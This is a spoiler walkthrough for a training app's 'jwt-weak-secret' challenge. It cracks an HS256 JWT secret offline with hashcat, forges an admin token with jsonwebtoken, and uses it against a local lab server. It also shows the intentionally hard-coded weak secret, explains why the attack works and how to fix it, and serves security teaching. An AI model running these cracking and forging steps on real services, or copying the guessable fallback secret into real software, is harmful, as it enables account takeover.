# Forged captain's armband (`jwt-weak-secret`) — SPOILER

> [!WARNING]
> Spoiler: this is the full solution. Try the in-app hints first.

**Difficulty:** 3★ · **Category:** authentication · **OWASP:** A07:2025 (Identification and Authentication Failures), A04:2025 (Insecure Design) · **CWE:** CWE-1391 (Use of Weak Credentials)

## Goal

Act as another manager by presenting a session token the app accepts but never issued. The app signs its JWTs with HS256 and, unless the operator sets a strong `JWT_SECRET`, with a weak built-in secret. Crack it offline and mint your own token.

> If `JWT_SECRET` is set to a strong random value, the signing key is not guessable and this challenge cannot be solved. It is designed for the default (empty) configuration.

## Walkthrough

All requests use the API at `http://127.0.0.1:3000` (the full stack; use `:3001` for `npm run dev`).

1. **Get a real token and look at it.** Register (or log in) and keep the token:

   ```bash
   TOKEN=$(curl -s http://127.0.0.1:3000/api/auth/register \
     -H 'Content-Type: application/json' \
     -d '{"username":"armband","email":"armband@example.test","password":"armband-raider-1","locale":"en"}' \
     | jq -r .token)
   echo "$TOKEN"
   ```

   A JWT is three base64url parts separated by dots: `header.payload.signature`. Decode the first two — they are plain JSON, no key needed:

   ```bash
   echo "$TOKEN" | cut -d. -f1 | base64 -d 2>/dev/null; echo
   echo "$TOKEN" | cut -d. -f2 | base64 -d 2>/dev/null; echo
   ```

   ```json
   {"alg":"HS256","typ":"JWT"}
   {"sub":31,"username":"armband","role":"manager","jti":"…","iat":…,"exp":…}
   ```

   `alg` is `HS256`: the signature is `HMAC-SHA256(header.payload, secret)` with a single shared secret. `sub` is your manager id — change it and you change who the server thinks you are, *if* you can re-sign.

2. **Crack the secret offline.** HMAC verification has no rate limit once you have a token: you try candidate secrets locally until one reproduces the signature. [hashcat](https://hashcat.net/) mode `16500` does exactly this. Save the token to a file and run it against a common wordlist:

   ```bash
   echo "$TOKEN" > jwt.txt
   hashcat -a 0 -m 16500 jwt.txt /usr/share/wordlists/rockyou.txt
   ```

   The secret is a common English word, so it falls almost immediately. (John the Ripper, `jwt2john`, works too.) The recovered secret is **`football`**.

   You can confirm it without hashcat — any HS256 verify against the word succeeds:

   ```bash
   node -e 'const jwt=require("jsonwebtoken");console.log(jwt.verify(process.argv[1],"football"))' "$TOKEN"
   ```

3. **Mint your own token.** Now you don't need `/auth/login` at all. Sign a token for a different `sub` (say the admin, id 1), keep `alg` as HS256, and you have a valid bearer. A few lines of Node with `jsonwebtoken`:

   ```bash
   FORGED=$(node -e '
     const jwt = require("jsonwebtoken");
     const token = jwt.sign(
       { sub: 1, username: "forged", role: "admin" },
       "football",
       { algorithm: "HS256", expiresIn: "24h" }
     );
     console.log(token);
   ')
   ```

   You don't have to start from scratch, either: decoding **your own** token, changing `sub` (and `username`) to someone else's and re-signing it with `football` works just as well. The edited token keeps your original `jti`, `iat` and `exp`, but it is no longer byte-for-byte a token the server issued, so it counts as forged:

   ```bash
   FORGED=$(node -e '
     const jwt = require("jsonwebtoken");
     const mine = jwt.decode(process.argv[1]);
     console.log(jwt.sign({ ...mine, sub: 1, username: "admin", role: "admin" }, "football", { algorithm: "HS256" }));
   ' "$TOKEN")
   ```

   Either way, the token's `iat` must be recent: a token signed before the app's token registry was created (for example, before the last `npm run db:reset`) is rejected with `401`, the same as an old session.

4. **Use it.** Send the forged token as the bearer:

   ```bash
   curl -s http://127.0.0.1:3000/api/me -H "Authorization: Bearer $FORGED" | jq
   ```

   The server verifies the signature (it matches, you used the real secret), reads `sub`, and answers as that manager. The challenge flips to solved the moment the forged token is accepted.

## Why it works

Two `// VULN(jwt-weak-secret)` spots:

- **`apps/api/src/config.ts`** — when `JWT_SECRET` is empty, unset or still `change-me`, the server signs tokens with a fixed, well-known word instead of a strong random value:

  ```ts
  // VULN(jwt-weak-secret): ... signs session tokens with this fixed, guessable secret.
  const WEAK_FALLBACK_SECRET = 'football';
  ```

  The verification itself is fine — it pins `algorithms: ['HS256']` in `apps/api/src/auth/jwt.ts`, so this is **not** an `alg:none` bug. The flaw is the *key*: an HS256 token is only as strong as its secret. A dictionary word gives no brute-force resistance, so an attacker who grabs any one token (their own is enough) recovers the secret offline, where no server rate limit applies, and can then forge tokens for anyone. Because the fallback secret is fixed rather than random-per-process, it is also stable across restarts — convenient for players, and exactly what makes it crackable.

- **`apps/api/src/auth/middleware.ts`** — detection. Every token the server issues is recorded as a SHA-256 hash of the exact token string in the `issued_tokens` table (migrations `002_issued_tokens.sql` and `003_issued_token_hashes.sql`; see `apps/api/src/auth/registry.ts`). A token with a valid signature that isn't byte-identical to one the server issued can only be one the client minted or edited itself:

  ```ts
  // VULN(jwt-weak-secret): ... A validly signed token that isn't byte-identical to
  // one we issued, and was signed after the registry was created, is one the client
  // minted or edited itself — only possible once the weak, guessable HS256 secret
  // has been cracked offline. ...
  const origin = await tokenOrigin(db, token, iat);
  if (origin === 'stale') return null;
  if (origin === 'forged') {
    await solve('jwt-weak-secret', { sub: user.id, role: user.role }, db); // (wrapped in try/catch)
  }
  ```

  A token whose `iat` is older than the registry (or that has no `iat`) is `stale`: it may be a real session from before a `db:reset` or an upgrade emptied the table, so it is rejected with `401` and never counts as a solve.

  Accepting the forged token is the real-world impact; the token registry is only how the scoreboard notices. With a strong `JWT_SECRET`, forging is impossible (the signature never verifies), so this branch is never reached and the challenge stays unsolved.

## How to fix it

- **Never ship a default or guessable signing secret.** Refuse to start without a strong one: generate at least 256 bits of randomness (`openssl rand -hex 32`) and fail closed if `JWT_SECRET` is empty or a known placeholder, instead of silently falling back.

  ```ts
  const secret = process.env.JWT_SECRET ?? '';
  if (secret.length < 32 || PLACEHOLDERS.has(secret)) {
    throw new Error('JWT_SECRET must be set to a strong random value (>= 32 chars).');
  }
  ```

- **Rotate keys** and support more than one valid key at a time (a `kid` header pointing at the current key) so you can retire a leaked secret without logging everyone out. Keep a short token TTL.
- Prefer **asymmetric signing** (RS256/EdDSA) for anything beyond a single process: the verifier holds only the public key, so a leak of that key does not let anyone forge tokens.
- Keep the algorithm **pinned** on verification (`algorithms: ['HS256']` or your chosen set) so a forged `alg` header can't downgrade the check — and never accept `alg: none`.
- Store secrets outside the code and image (environment, secret manager), never committed.

## References

- OWASP Top 10:2025 — A07 Identification and Authentication Failures, A04 Insecure Design: <https://owasp.org/Top10/2025/>
- CWE-1391: Use of Weak Credentials: <https://cwe.mitre.org/data/definitions/1391.html>
- CWE-326: Inadequate Encryption Strength · CWE-798: Use of Hard-coded Credentials: <https://cwe.mitre.org/data/definitions/326.html>
- PortSwigger Web Security Academy — JWT attacks (incl. brute-forcing weak secrets): <https://portswigger.net/web-security/jwt>
- OWASP JSON Web Token Cheat Sheet: <https://cheatsheetseries.owasp.org/cheatsheets/JSON_Web_Token_for_Java_Cheat_Sheet.html>
- hashcat mode 16500 (JWT): <https://hashcat.net/wiki/doku.php?id=example_hashes>
